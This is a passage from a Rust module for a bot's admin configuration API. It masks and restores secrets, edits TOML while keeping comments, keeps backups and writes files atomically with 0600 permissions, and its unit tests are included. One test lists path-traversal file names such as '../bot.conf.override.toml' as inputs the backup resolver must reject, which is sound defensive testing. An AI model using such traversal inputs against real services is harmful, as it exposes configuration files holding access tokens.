        return raw.to_string();
    };
    let mut changed = false;
    for path in masked {
        let segments: Vec<&str> = path.split('.').collect();
        if let Some(item) = item_at_toml_path(&mut document, &segments)
            && let Some(value) = item.as_value_mut()
        {
            *value = TomlValue::from(MASK);
            changed = true;
        }
    }
    if changed {
        document.to_string()
    } else {
        raw.to_string()
    }
}

/// 写回时把 `MASK` 还原成磁盘上现存的真实值（`MASK` = "这个密钥我不改"）。
fn restore_masked_secrets(candidate: &str, current: &str, masked: &[String]) -> String {
    if masked.is_empty() {
        return candidate.to_string();
    }
    let (Ok(mut target), Ok(source)) = (
        candidate.parse::<DocumentMut>(),
        current.parse::<DocumentMut>(),
    ) else {
        return candidate.to_string();
    };
    let mut restored = false;
    for path in masked {
        let segments: Vec<&str> = path.split('.').collect();
        // 磁盘上没有这个键（或它本来就没值）就没什么可还原的。
        let Some(existing_value) = value_at_toml_path(&source, &segments) else {
            continue;
        };
        let Some(item) = item_at_toml_path(&mut target, &segments) else {
            continue;
        };
        if item.as_value().and_then(TomlValue::as_str) == Some(MASK) {
            *item = Item::Value(existing_value);
            restored = true;
        }
    }
    if restored {
        target.to_string()
    } else {
        candidate.to_string()
    }
}

/// 递归找出名字像密钥的字段（用于通用 TOML 文件）。
fn mask_generic(value: &mut Value, path: &mut Vec<String>, masked: &mut Vec<String>) {
    match value {
        Value::Object(map) => {
            for (key, child) in map.iter_mut() {
                path.push(key.clone());
                if is_secret_key(key) && child.as_str().is_some_and(|text| !text.is_empty()) {
                    *child = Value::String(MASK.to_string());
                    masked.push(path.join("."));
                } else {
                    mask_generic(child, path, masked);
                }
                path.pop();
            }
        }
        Value::Array(items) => {
            for (index, child) in items.iter_mut().enumerate() {
                path.push(index.to_string());
                mask_generic(child, path, masked);
                path.pop();
            }
        }
        _ => {}
    }
}

fn discover_secret_paths(value: &Value) -> Vec<Vec<String>> {
    let mut found = Vec::new();
    collect_secret_paths(value, &mut Vec::new(), &mut found, false);
    found
}

fn collect_secret_paths(
    value: &Value,
    path: &mut Vec<String>,
    found: &mut Vec<Vec<String>>,
    secret_context: bool,
) {
    match value {
        Value::Object(map) => {
            for (key, child) in map {
                path.push(key.clone());
                let secret = secret_context || is_secret_key(key);
                if secret && child.is_string() {
                    found.push(path.clone());
                } else {
                    collect_secret_paths(child, path, found, secret);
                }
                path.pop();
            }
        }
        // **数组也要下钻。** 原来这里写的是 `let Value::Object(map) = value else { return }`
        // ——遇到数组整支放弃，于是 `[[tools.mcp_servers]].env` 里的密钥
        // （那正是 MCP 服务塞 API key 的地方）**一个都没被发现**，
        // 配置页于是把明文原样回显，而打码清单还声称打过。
        //
        // 段用下标表示：`tools.mcp_servers.0.env.BRAVE_API_KEY`。
        // `secret_context` 照旧往下传：数组本身不改变"这是不是一个密钥上下文"。
        Value::Array(items) => {
            for (index, child) in items.iter().enumerate() {
                path.push(index.to_string());
                collect_secret_paths(child, path, found, secret_context);
                path.pop();
            }
        }
        _ => {}
    }
}

/// 键名看起来是不是"密钥本身"。
///
/// `*_env` / `*_file` 指向的是"密钥放在哪儿"（环境变量名、文件路径），
/// 把它们一起打码会让界面连"当前用的是哪个环境变量"都看不到，而且保存时
/// 会被当成"不修改"而跳过。
fn is_secret_key(key: &str) -> bool {
    let lowered = key.to_ascii_lowercase();
    if lowered.ends_with("_env") || lowered.ends_with("_file") || lowered.ends_with("_path") {
        return false;
    }
    SECRET_KEY_HINTS.iter().any(|hint| lowered.contains(hint))
}

fn value_at_mut<'a>(value: &'a mut Value, path: &[String]) -> Option<&'a mut Value> {
    let mut current = value;
    for segment in path {
        current = match current {
            Value::Object(map) => map.get_mut(segment)?,
            Value::Array(items) => items.get_mut(segment.parse::<usize>().ok()?)?,
            _ => return None,
        };
    }
    Some(current)
}

/// 文件里真正写出来的字段路径（用于区分"默认值"与"显式配置"）。
fn present_paths(source: &str) -> Vec<String> {
    let document = match source.parse::<DocumentMut>() {
        Ok(document) => document,
        Err(_) => return Vec::new(),
    };
    let mut paths = Vec::new();
    collect_paths(document.as_table(), &mut Vec::new(), &mut paths);
    paths.sort();
    paths
}

fn collect_paths(table: &Table, prefix: &mut Vec<String>, paths: &mut Vec<String>) {
    for (key, item) in table.iter() {
        prefix.push(key.to_string());
        match item {
            Item::Table(child) => collect_paths(child, prefix, paths),
            Item::ArrayOfTables(tables) => {
                paths.push(prefix.join("."));
                if let Some(first) = tables.iter().next() {
                    collect_paths(first, prefix, paths);
                }
            }
            Item::Value(_) => paths.push(prefix.join(".")),
            Item::None => {}
        }
        prefix.pop();
    }
}

/// 把一个 `分组.字段` 的改动写进 TOML 文档。
fn apply_change(document: &mut DocumentMut, key: &str, value: &Value) -> anyhow::Result<()> {
    let segments: Vec<&str> = key
        .split('.')
        .map(str::trim)
        .filter(|segment| !segment.is_empty())
        .collect();
    if segments.is_empty() {
        anyhow::bail!("字段名不能为空");
    }
    if segments
        .iter()
        .any(|segment| segment.contains(['[', ']', '"']))
    {
        anyhow::bail!("字段名不合法");
    }

    let mut table = document.as_table_mut();
    for segment in &segments[..segments.len() - 1] {
        let entry = table
            .entry(segment)
            .or_insert_with(|| Item::Table(Table::new()));
        if !entry.is_table() {
            // 原来是个标量却要往下写子字段：说明调用方给错了路径，
            // 直接报错比悄悄把它换成表更安全。
            anyhow::bail!("{segment} 已经是标量，不能写入子字段");
        }
        table = entry
            .as_table_mut()
            .ok_or_else(|| anyhow::anyhow!("{segment} 不是表"))?;
    }

    let last = segments[segments.len() - 1];
    if value.is_null() {
        // null 表示"删掉这个键，回到默认值"。
        table.remove(last);
        return Ok(());
    }

    let item = json_to_item(value)?;
    if let Some(existing) = table.get_mut(last)
        && let Some(existing_value) = existing.as_value_mut()
        && let Item::Value(new_value) = item.clone()
    {
        // 原地换值：`table.insert` 会把整个 Item（连同它的 decor）换成新的，
        // 那样键上方和行尾的注释就没了——运维写在配置里的说明比新值本身更值钱，
        // 所以这里显式把原来的 decor 搬回来。
        let decor = existing_value.decor().clone();
        *existing_value = new_value;
        *existing_value.decor_mut() = decor;
        return Ok(());
    }

    table.insert(last, item);
    Ok(())
}

fn json_to_item(value: &Value) -> anyhow::Result<Item> {
    let item = match value {
        Value::Null => Item::None,
        Value::Bool(flag) => Item::Value(TomlValue::from(*flag)),
        Value::Number(number) => {
            if let Some(integer) = number.as_i64() {
                Item::Value(TomlValue::from(integer))
            } else if let Some(float) = number.as_f64() {
                Item::Value(TomlValue::from(float))
            } else {
                anyhow::bail!("不支持的数值 {number}");
            }
        }
        Value::String(text) => Item::Value(TomlValue::from(text.as_str())),
        Value::Array(items) => {
            if items.iter().all(Value::is_object) && !items.is_empty() {
                let mut tables = ArrayOfTables::new();
                for item in items {
                    let mut table = Table::new();
                    fill_table(&mut table, item)?;
                    tables.push(table);
                }
                Item::ArrayOfTables(tables)
            } else {
                let mut array = Array::new();
                for item in items {
                    match json_to_item(item)? {
                        Item::Value(value) => array.push(value),
                        _ => anyhow::bail!("数组里不能嵌套表数组"),
                    }
                }
                Item::Value(TomlValue::Array(array))
            }
        }
        Value::Object(map) => {
            let mut table = Table::new();
            for (key, child) in map {
                table.insert(key, json_to_item(child)?);
            }
            Item::Table(table)
        }
    };
    Ok(item)
}

fn fill_table(table: &mut Table, value: &Value) -> anyhow::Result<()> {
    let Value::Object(map) = value else {
        anyhow::bail!("数组元素必须是对象");
    };
    for (key, child) in map {
        table.insert(key, json_to_item(child)?);
    }
    Ok(())
}

/// 保存前把现有文件复制成 `*.bak.<时间戳>`，并清理超过上限的旧备份。
fn backup(path: &Path) -> Result<Option<PathBuf>, ApiError> {
    if !path.exists() {
        return Ok(None);
    }
    let stamp = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|duration| duration.as_millis())
        .unwrap_or_default();
    // 同一毫秒内连续两次保存（例如回滚紧跟着保存）不能互相覆盖，
    // 否则"上一次的备份"会被刚写坏的内容顶掉。
    let mut backup_path = PathBuf::from(format!("{}.bak.{stamp}", path.display()));
    let mut suffix = 0;
    while backup_path.exists() {
        suffix += 1;
        backup_path = PathBuf::from(format!("{}.bak.{stamp}.{suffix}", path.display()));
    }
    fs::copy(path, &backup_path)
        .map_err(|error| ApiError::internal(format!("备份失败: {error}")))?;

    let mut existing = backups_of(path);
    existing.sort();
    while existing.len() > MAX_BACKUPS {
        let oldest = existing.remove(0);
        let _ = fs::remove_file(oldest);
    }
    Ok(Some(backup_path))
}

/// 某个文件的备份列表，按时间从旧到新。
///
/// 备份与目标文件**同目录**（`backup()` 就是这么写的），所以必须去目标文件所在
/// 目录里找。早先这里扫的是进程 CWD，而生产的 CWD 是只读的发布目录
/// (`current/`)，与覆盖配置所在的运行时可写目录不是同一个——于是
/// `bot.conf.override.toml` 的备份在后台永远看不见：列表恒为空（`backups=0`）、
/// 还原接口够不着，连 `backup()` 里的 `MAX_BACKUPS` 清理也从没对它执行过。
fn backups_of(path: &Path) -> Vec<PathBuf> {
    let Some(name) = path.file_name().and_then(|name| name.to_str()) else {
        return Vec::new();
    };
    let prefix = format!("{name}.bak.");
    let mut found = Vec::new();
    if let Ok(entries) = fs::read_dir(backup_dir(path)) {
        for entry in entries.flatten() {
            if entry.file_name().to_string_lossy().starts_with(&prefix) {
                found.push(entry.path());
            }
        }
    }
    found.sort();
    found
}

/// 备份所在目录：目标文件的父目录。
///
/// `config_path()` 对主配置返回的是裸文件名（相对工作目录），它的
/// `parent()` 是空串，这时按当前目录处理。
fn backup_dir(path: &Path) -> &Path {
    match path.parent() {
        Some(parent) if !parent.as_os_str().is_empty() => parent,
        _ => Path::new("."),
    }
}

fn backup_target(backup_name: &str) -> Option<String> {
    // `bot.conf.toml.bak.<毫秒>` 或 `.bak.<毫秒>.<自增>`。
    let (base, _) = backup_name.split_once(".bak.")?;
    MANAGED_FILES
        .iter()
        .find(|name| **name == base)
        .map(|name| (*name).to_string())
}

/// 只接受形如 `bot.conf.toml.bak.1730000000` 的备份名，避免被当成任意路径读。
///
/// 在**目标文件所在目录**里解析：主配置在只读的发布目录、覆盖配置在运行时可写
/// 目录，两者目录不同；按进程 CWD 解析在生产上只会指向发布目录，覆盖配置的备份
/// 因此既列不出来、也还不了原。
fn resolve_backup(name: &str) -> Result<PathBuf, ApiError> {
    let target_name = backup_target(name).ok_or_else(|| ApiError::bad_request("备份名不合法"))?;
    let target = config_path(&target_name)?;
    resolve_backup_in(backup_dir(&target), name)
}

/// 在一个目录里定位备份文件。
///
/// 名字形状的校验也放在这里，而不是只放在调用方：任何新增的调用点都不会因为
/// 忘了先校验而把它变成任意路径读取。
fn resolve_backup_in(directory: &Path, name: &str) -> Result<PathBuf, ApiError> {
    if name.is_empty() || name.contains('/') || name.contains('\\') || name.contains("..") {
        return Err(ApiError::bad_request("备份名不合法"));
    }
    let path = directory.join(name);
    if !path.is_file() {
        return Err(ApiError::not_found("备份不存在"));
    }
    Ok(path)
}

/// 原子写：同目录临时文件 + rename，避免半截配置被读到。
///
/// 标注接口（`annotation_api`）复用它：改一份 JSONL 批次和改配置一样，
/// 都不能让读者（例如离线训练器）看到写了一半的文件。
pub(crate) fn write_atomically(path: &Path, text: &str) -> std::io::Result<()> {
    let temp = PathBuf::from(format!("{}.tmp.{}", path.display(), std::process::id()));
    fs::write(&temp, text)?;
    if let Ok(metadata) = fs::metadata(path) {
        // 保留原有权限（配置里可能有 Token，通常是 600）。
        let _ = fs::set_permissions(&temp, metadata.permissions());
    }
    match fs::rename(&temp, path) {
        Ok(()) => Ok(()),
        Err(error) => {
            let _ = fs::remove_file(&temp);
            Err(error)
        }
    }
}

/// 0600 权限位（只管属主读写）。非 Unix 平台没有这套位，返回 `None` 表示不设。
fn private_permissions() -> Option<fs::Permissions> {
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        Some(fs::Permissions::from_mode(0o600))
    }
    #[cfg(not(unix))]
    {
        None
    }
}

/// 私密写：与 [`write_atomically`] 相同，但**强制** 0600，而不是保留原权限。
///
/// 给运行时覆盖配置用：它可能装着 `server.api_key` 这类密钥，而"保留原权限"在
/// 文件本来就是 0644 时等于把密钥交出去。先设临时文件的权限再 rename，所以文件
/// 从出现的第一刻就是 0600，中间没有窗口。
pub(crate) fn write_atomically_private(path: &Path, text: &str) -> std::io::Result<()> {
    let temp = PathBuf::from(format!("{}.tmp.{}", path.display(), std::process::id()));
    fs::write(&temp, text)?;
    if let Some(permissions) = private_permissions() {
        fs::set_permissions(&temp, permissions)?;
    }
    match fs::rename(&temp, path) {
        Ok(()) => Ok(()),
        Err(error) => {
            let _ = fs::remove_file(&temp);
            Err(error)
        }
    }
}

/// 按目标文件选写入方式：运行时覆盖配置一律 0600，其余沿用原行为。
///
/// 本进程已经采纳过的主配置 / 覆盖配置，如果磁盘戳变了，拒绝写入（409）。
/// 没采纳过的路径（测试用的临时文件）照常写。
fn write_config_file(path: &Path, text: &str) -> Result<(), ApiError> {
    if let Some(name) = stamp_name(path) {
        config_stamps::ensure_current(name, path).map_err(ApiError::conflict)?;
    }
    let wrote = if path == config::override_file_path() {
        write_atomically_private(path, text)
    } else {
        write_atomically(path, text)
    };
    wrote.map_err(|error| write_hint(path, &error))?;
    if let Some(name) = stamp_name(path) {
        config_stamps::adopt_named(name, path);
    }
    Ok(())
}

fn stamp_name(path: &Path) -> Option<&'static str> {
    if config_stamps::same_file(path, &config::main_config_path()) {
        Some(config_stamps::MAIN_CONFIG)
    } else if config_stamps::same_file(path, &config::override_file_path()) {
        Some(config_stamps::OVERRIDE_CONFIG)
    } else {
        None
    }
}

fn self_tune_write_lock() -> std::sync::MutexGuard<'static, ()> {
    static LOCK: Mutex<()> = Mutex::new(());
    LOCK.lock().unwrap_or_else(|poisoned| poisoned.into_inner())
}

struct PreparedOverride {
    raw: String,
    existed: bool,
    candidate: String,
    config: config::ModelConfig,
    applied: Vec<String>,
}

/// 自调提案的校验：和 [`apply_self_tune_override`] 同一条准备路径，但不落盘。
pub(crate) fn preview_self_tune_override(
    path: &Path,
    changes: &BTreeMap<String, Value>,
) -> Result<(), String> {
    let _guard = self_tune_write_lock();
    prepare_self_tune_override(path, changes).map(|_| ())
}

/// 把白名单键写进运行时覆盖配置。
///
/// 和 `POST /api/config/patch` 走同一套：`toml_edit` 只改点名的键、先校验、先备份、
/// 0600 原子写、再 `config::install`。不接受整份文本。宿主执行面内容若有变化，
/// 直接拒绝，不发行管理端 nonce——模型这条路碰不到那两个键。
///
/// 热更新失败时把覆盖文件写回准备前的文本（原先没有文件就删掉），内存配置保持
/// 写入前的样子。
pub(crate) fn apply_self_tune_override(
    path: &Path,
    changes: &BTreeMap<String, Value>,
) -> Result<Vec<String>, String> {
    let _guard = self_tune_write_lock();
    let prepared = prepare_self_tune_override(path, changes)?;
    let _backup = backup(path).map_err(api_text)?;
    if let Some(name) = stamp_name(path) {
        config_stamps::ensure_current(name, path)?;
    }
    if let Err(error) = write_atomically_private(path, &prepared.candidate) {
        return Err(api_text(write_hint(path, &error)));
    }
    if let Some(name) = stamp_name(path) {
        config_stamps::adopt_named(name, path);
    }
    if let Err(error) = config::install(prepared.config) {
        let restored = restore_override_text(path, prepared.existed, &prepared.raw);
        return Err(format!(
            "热更新失败，覆盖文件{}：{error:#}",
            if restored {
                "已回到写入前"
            } else {
                "回滚也失败了"
            }
        ));
    }
    println!(
        "[INFO] 主人确认自调配置：已写入覆盖配置（{}）",
        prepared.applied.join("、")
    );
    Ok(prepared.applied)
}

fn prepare_self_tune_override(
    path: &Path,
    changes: &BTreeMap<String, Value>,
) -> Result<PreparedOverride, String> {
    let changes = crate::config::self_tune::normalize(changes)?;
    let file = managed_file(OVERRIDE_CONFIG).map_err(api_text)?;
    let raw = read_config_text(path, file).map_err(api_text)?;
    let existed = path.is_file();
    let (candidate, applied, _skipped) = changed_document(&raw, &changes).map_err(api_text)?;
    if applied.is_empty() {
        return Err("没有实际改动，没有写入".to_string());
    }
    if candidate.len() > MAX_CONFIG_BYTES {
        return Err("配置文本过大，没有写入".to_string());
    }
    if let Some((changed, _)) = host_execution_change(&raw, &candidate) {
        return Err(format!(
            "自调不能改宿主执行面（{}），没有写入",
            changed.join("、")
        ));
    }
    let validated = validate_candidate(file, &candidate).map_err(api_text)?;
    let Some(config) = validated else {
        return Err("覆盖配置没有通过校验，没有写入".to_string());
    };
    Ok(PreparedOverride {
        raw,
        existed,
        candidate,
        config,
        applied,
    })
}

fn restore_override_text(path: &Path, existed: bool, raw: &str) -> bool {
    if existed {
        write_atomically_private(path, raw).is_ok()
    } else {
        fs::remove_file(path).is_ok()
    }
}

fn api_text(error: ApiError) -> String {
    error.message
}

/// 启动时把已存在的覆盖配置收紧到 0600（以及它的备份）。
///
/// 覆盖配置可能是历史版本以 0644 落下的（那时它只存普通字段上），而现在已经允许
/// 在里面写密钥。返回被收紧的文件数，供启动日志说明。
pub(crate) fn tighten_private_config_permissions() -> usize {
    let Some(permissions) = private_permissions() else {
        return 0;
    };
    let mut tightened = 0;
    let mut paths = vec![config::override_file_path()];
    paths.extend(backups_of(&config::override_file_path()));
    for path in paths {
        let Ok(metadata) = fs::metadata(&path) else {
            continue;
        };
        if metadata.permissions().readonly() || metadata.permissions() == permissions {
            continue;
        }
        if fs::set_permissions(&path, permissions.clone()).is_ok() {
            tightened += 1;
        }
    }
    tightened
}

#[cfg(test)]
mod tests {
    use super::*;

    /// 后台「配置」页能不能真的把自动回收切起来——这条链路是"不登录服务器就能
    /// 从影子档切到 active"的全部依据，值得直接钉住。
    ///
    /// `changed_document` 是那条链路的纯函数部分（表单 → TOML 文本），
    /// 它必须能把 `traffic.turn_reclaim_enabled` 写进 `[traffic]` 段、
    /// 并且**保留文件里原有的注释**（覆盖配置是手写文档，不能被后台抹掉）。
    #[test]
    fn the_config_page_can_flip_automatic_reclaim() {
        let raw = "# 运行时覆盖配置\n[traffic]\n# 只记账、只打日志\nturn_stall_secs = 300\n";
        let mut changes = BTreeMap::new();
        changes.insert(
            "traffic.turn_reclaim_enabled".to_string(),
            Value::Bool(true),
        );
        changes.insert("traffic.turn_reclaim_secs".to_string(), Value::from(900));

        let (updated, applied, skipped) =
            changed_document(raw, &changes).expect("这两个键应当能写进去");
        assert!(skipped.is_empty(), "不是密钥，不该被跳过：{skipped:?}");
        assert!(applied.contains(&"traffic.turn_reclaim_enabled".to_string()));
        assert!(updated.contains("turn_reclaim_enabled = true"), "{updated}");
        assert!(updated.contains("turn_reclaim_secs = 900"), "{updated}");
        assert!(
            updated.contains("# 只记账、只打日志"),
            "写回时必须保留原注释：{updated}"
        );
        // 写回之后必须仍是合法 TOML，且解析出来的就是新值。
        let parsed: toml_edit::DocumentMut = updated.parse().expect("写回后应当仍是合法 TOML");
        assert_eq!(
            parsed["traffic"]["turn_reclaim_enabled"].as_bool(),
            Some(true)
        );
    }

    /// 写主配置时必须把磁盘上的运行时覆盖一并算进去。
    ///
    /// 单独校验主配置的后果不只是误判跨段规则：`write_raw`/`patch`/`restore_backup`
    /// 都会 `install` 校验结果，于是后台改一个主配置字段，会把覆盖里的设置**从内存里
    /// 挤掉**（磁盘上还在），要等下次重启才回来，而界面上看不出任何异常。
    #[test]
    fn writing_the_main_config_keeps_the_runtime_override() {
        let dir = std::env::temp_dir().join(format!("kovi-admin-cfg-{}", std::process::id()));
        std::fs::create_dir_all(&dir).expect("应建临时目录");
        let override_path = dir.join("bot.conf.override.toml");
        std::fs::write(&override_path, "[vision]\nprovider = \"intrinsic\"\n")
            .expect("应写临时覆盖");

        let file = managed_file("bot.conf.toml").expect("主配置应在白名单里");
        // 用 `[proactive]` 段：`push_probability_percent` 属于它。原先这里写的是
        // `[model]`，那个键会被静默忽略却仍通过校验——现在未知键会被拒收，正好
        // 说明这条检查接上了（见下面的 `unknown_keys_are_rejected_before_writing`）。
        let validated = validate_candidate_with_override(
            file,
            "[proactive]\npush_probability_percent = 35\n",
            &override_path,
        )
        .expect("候选主配置应通过校验")
        .expect("类型化文件应返回解析结果");
        assert_eq!(
            validated.vision().provider(),
            "intrinsic",
            "写主配置不能把运行时覆盖丢掉"
        );

        // 覆盖文件本身走另一条分支（与主配置合并），确认没被改坏。
        let override_file = managed_file("bot.conf.override.toml").expect("覆盖配置应在白名单里");
        assert!(
            validate_candidate_with_override(
                override_file,
                "[vision]\nprovider = \"intrinsic\"\n",
                &override_path,
            )
            .is_ok()
        );

        std::fs::remove_file(&override_path).ok();
        std::fs::remove_dir(&dir).ok();
    }

    /// 未知键必须在**写盘之前**被拒收，而不是保存成功后静默忽略。
    ///
    /// 这是审计"配了却不生效"得到的结论：`ModelConfig` 没有 `deny_unknown_fields`，
    /// 拼错或写错段落的键会被 serde 丢掉——界面上保存成功、值也查得到，运行时却
    /// 毫无变化。启动时只能告警（老配置可能留着废弃键），写盘这一刻才能真正拦住。
    #[test]
    fn unknown_keys_are_rejected_before_writing() {
        let dir = std::env::temp_dir().join(format!("kovi-admin-unknown-{}", std::process::id()));
        std::fs::create_dir_all(&dir).expect("应建临时目录");
        let override_path = dir.join("bot.conf.override.toml");
        let file = managed_file("bot.conf.toml").expect("主配置应在白名单里");

        // 写错段落 + 拼错名字：两条都必须被点名拒收。
        let error = validate_candidate_with_override(
            file,
            "[model]\npush_probability_percent = 35\n[proactive]\ntypo_field = 1\n",
            &override_path,
        )
        .expect_err("未知键必须在写盘前被拒收");
        let message = format!("{error:?}");
        assert!(
            message.contains("model.push_probability_percent"),
            "要指出具体是哪个键写错了段落：{message}"
        );
        assert!(message.contains("proactive.typo_field"), "拼错的键也要点名");

        // 合法配置仍然照常通过（没有把正常保存一起挡掉）。
        assert!(
            validate_candidate_with_override(
                file,
                "[proactive]\npush_probability_percent = 35\n",
                &override_path,
            )
            .is_ok(),
            "合法配置不该被这条检查误伤"
        );

        // 群聊续聊上限是合法键（0 = 群里不跟自己的回复再开口）。
        assert!(
            validate_candidate_with_override(
                file,
                "[proactive]\nautonomous_conversation_group_max_turns = 1\n",
                &override_path,
            )
            .is_ok(),
            "群聊续聊上限不该被拒收"
        );

        std::fs::remove_dir(&dir).ok();
    }

    /// 原始编辑器的打码/还原必须成对：只打码不还原，管理员点一次保存就把密钥写成
    /// `********`；只还原不打码，密钥就一直在屏幕上。
    #[test]
    fn raw_secrets_are_masked_for_display_and_restored_on_write() {
        let current = "[server]\n# 桥的访问令牌\naccess_token = \"real-token\"\nport = 3001\n";
        let masked = vec!["server.access_token".to_string()];

        let display = mask_raw_secrets(current, &masked);
        assert!(!display.contains("real-token"), "密钥不能回显: {display}");
        assert!(display.contains(MASK));
        assert!(display.contains("port = 3001"), "别的键要原样保留");
        assert!(display.contains("# 桥的访问令牌"), "注释要原样保留");

        // 原样存回：还原成磁盘真值。
        let saved = restore_masked_secrets(&display, current, &masked);
        assert!(
            saved.contains("real-token"),
            "原样保存不能把密钥换成星号: {saved}"
        );
        assert!(!saved.contains(MASK));

        // 改了别的字段：密钥同样要保住。
        let edited = display.replace("port = 3001", "port = 3002");
        let saved = restore_masked_secrets(&edited, current, &masked);
        assert!(saved.contains("real-token") && saved.contains("port = 3002"));

        // 管理员显式轮换了密钥：要写进去，不能被他刚填的值之外的东西覆盖。
        let rotated = display.replace(MASK, "new-token");
        let saved = restore_masked_secrets(&rotated, current, &masked);
        assert!(saved.contains("new-token"), "轮换要生效: {saved}");

        // 路径在本文件里不存在（密钥只在覆盖里）时不该改动任何东西。
        let untouched = mask_raw_secrets(current, &["other.secret".to_string()]);
        assert_eq!(untouched, current);
    }

    #[test]
    fn a_bare_config_name_is_backed_up_in_the_working_directory() {
        assert_eq!(backup_dir(Path::new("bot.conf.toml")), Path::new("."));
        assert_eq!(
            backup_dir(Path::new("/var/lib/kovi/runtime/bot.conf.override.toml")),
            Path::new("/var/lib/kovi/runtime")
        );
    }

    #[test]
    fn backups_are_listed_from_the_target_directory_not_the_working_directory() {
        // 生产上 CWD 是只读的发布目录，覆盖配置的备份在运行时可写目录里，
        // 两者不是同一个目录——所以定位必须跟着目标文件走。
        let dir = std::env::temp_dir().join(format!("kovi-config-backups-{}", std::process::id()));
        fs::create_dir_all(&dir).expect("应能建临时目录");
        let target = dir.join("bot.conf.override.toml");
        fs::write(&target, "enabled = true\n").expect("应能写目标文件");
        let older = dir.join("bot.conf.override.toml.bak.1000");
        let newer = dir.join("bot.conf.override.toml.bak.2000");
        fs::write(&older, "old\n").expect("应能写备份");
        fs::write(&newer, "new\n").expect("应能写备份");
        // 同目录里别的文件的备份不能被算进来（前缀必须连文件名一起匹配）。
        fs::write(dir.join("bot.conf.toml.bak.3000"), "other\n").expect("应能写备份");

        assert_eq!(
            backups_of(&target),
            vec![older, newer],
            "应按时间从旧到新，且只列自己的备份"
        );

        fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn backup_names_resolve_inside_the_target_directory_and_reject_traversal() {
        let dir = std::env::temp_dir().join(format!("kovi-config-restore-{}", std::process::id()));
        fs::create_dir_all(&dir).expect("应能建临时目录");
        let name = "bot.conf.override.toml.bak.1789323903611";
        fs::write(dir.join(name), "raw\n").expect("应能写备份");

        assert_eq!(
            resolve_backup_in(&dir, name).expect("同目录的备份应当解析得到"),
            dir.join(name)
        );
        for rejected in [
            "",
            "../bot.conf.override.toml",
            "sub/dir.bak.1",
            "a\\b",
            ".",
        ] {
            assert!(
                resolve_backup_in(&dir, rejected).is_err(),
                "{rejected:?} 不该被接受"
            );
        }
        assert!(
            resolve_backup_in(&dir, "bot.conf.override.toml.bak.404").is_err(),
            "不存在的备份应当报错"
        );

        fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn scalar_changes_are_applied_without_touching_comments() {
        let source = "# 顶部注释\n[memory]\n# 记忆条数\nmax_entries = 1000\n";
        let mut document = source.parse::<DocumentMut>().expect("应可解析");
        apply_change(&mut document, "memory.max_entries", &json!(500)).expect("应可写入");
        let text = document.to_string();
        assert!(text.contains("# 顶部注释"));
        assert!(text.contains("# 记忆条数"));
        assert!(text.contains("max_entries = 500"));
        assert!(!text.contains("1000"));
    }

    #[test]
    fn missing_tables_are_created_on_demand() {
        let mut document = "".parse::<DocumentMut>().expect("空文档应可解析");
        apply_change(&mut document, "executive.conflict.threshold", &json!(0.7))
            .expect("应可创建中间表");
        let text = document.to_string();
        assert!(text.contains("[executive.conflict]"), "实际: {text}");
        assert!(text.contains("threshold = 0.7"));
    }

    #[test]
    fn null_removes_the_key_so_defaults_apply_again() {
        let mut document = "[identity]\nowner_person_id = \"abc\"\n"
            .parse::<DocumentMut>()
            .expect("应可解析");
        apply_change(&mut document, "identity.owner_person_id", &Value::Null).expect("应可删除");
        assert!(!document.to_string().contains("owner_person_id"));
    }

    #[test]
    fn arrays_of_tables_round_trip() {
        let mut document = "".parse::<DocumentMut>().expect("空文档应可解析");
        let value = json!([{ "name": "notes", "command": "notes-mcp", "args": ["--stdio"] }]);
        apply_change(&mut document, "tools.mcp_servers", &value).expect("应可写入数组表");
        let text = document.to_string();
        assert!(text.contains("[[tools.mcp_servers]]"), "实际: {text}");
        assert!(text.contains("command = \"notes-mcp\""));
    }

    #[test]
    fn array_replacement_keeps_the_comment_above_the_key() {
        let mut document = "# 受信任的 MCP 服务\ntools_placeholder = 1\n"
            .parse::<DocumentMut>()
            .expect("应可解析");
        apply_change(&mut document, "tools_placeholder", &json!([1, 2])).expect("应可写入数组");
        let text = document.to_string();
        assert!(text.contains("# 受信任的 MCP 服务"), "实际: {text}");
    }

    #[test]
    fn scalar_cannot_be_replaced_by_a_table() {
        let mut document = "[memory]\nmax_entries = 1000\n"
            .parse::<DocumentMut>()
            .expect("应可解析");
        let error = apply_change(&mut document, "memory.max_entries.value", &json!(1))
            .expect_err("标量下写子字段必须失败");
        assert!(error.to_string().contains("标量"));
    }

    #[test]
    fn secret_fields_are_masked_and_paths_reported() {
        let values = json!({
            "server_config": { "actor_authorization": "secret-value", "url": "https://example.com" },
            "admin": { "token": "", "port": 6098 },
        });
        let (masked, paths) = mask_typed(values);
        assert_eq!(masked["server_config"]["actor_authorization"], MASK);
        assert_eq!(masked["server_config"]["url"], "https://example.com");
        // 空密钥不需要打码：它本来就没有秘密。
        assert_eq!(masked["admin"]["token"], "");
        assert!(paths.contains(&"server_config.actor_authorization".to_string()));
    }

    #[test]
    fn secret_detection_skips_pointers_to_secrets() {
        // 真正的密钥
        assert!(is_secret_key("access_token"));
        assert!(is_secret_key("pulse_cookie"));
        assert!(is_secret_key("actor_authorization"));
        // 「密钥放在哪里」不是密钥
        assert!(!is_secret_key("token_env"));
        assert!(!is_secret_key("api_key_env"));
        assert!(!is_secret_key("bridge_token_file"));
    }

    #[test]
    fn backup_target_accepts_millisecond_names() {
        assert_eq!(
            backup_target("bot.conf.toml.bak.1789266118123.2").as_deref(),
            Some("bot.conf.toml")
        );
    }

    #[test]
    fn generic_files_mask_token_like_keys_only() {
        let mut values = json!({
            "server": { "host": "127.0.0.1", "access_token": "abc" },
            "config": { "debug": false },
        });
        let mut masked = Vec::new();
        mask_generic(&mut values, &mut Vec::new(), &mut masked);
        assert_eq!(values["server"]["access_token"], MASK);
        assert_eq!(values["server"]["host"], "127.0.0.1");
        assert_eq!(masked, vec!["server.access_token".to_string()]);
    }

    #[test]
    fn present_paths_lists_what_the_file_actually_sets() {
        let source = "[memory]\nmax_entries = 1000\n\n[executive.conflict]\nthreshold = 0.6\n";
        let paths = present_paths(source);
        assert!(paths.contains(&"memory.max_entries".to_string()));
        assert!(paths.contains(&"executive.conflict.threshold".to_string()));
        assert!(!paths.contains(&"memory.retention_days".to_string()));
    }

    #[test]
    fn restart_sections_are_detected_from_changed_paths() {
        assert_eq!(
            restart_sections_hit(&["tools.web_fetch_enabled".to_string()]),
            vec!["tools".to_string()]
        );
        assert_eq!(
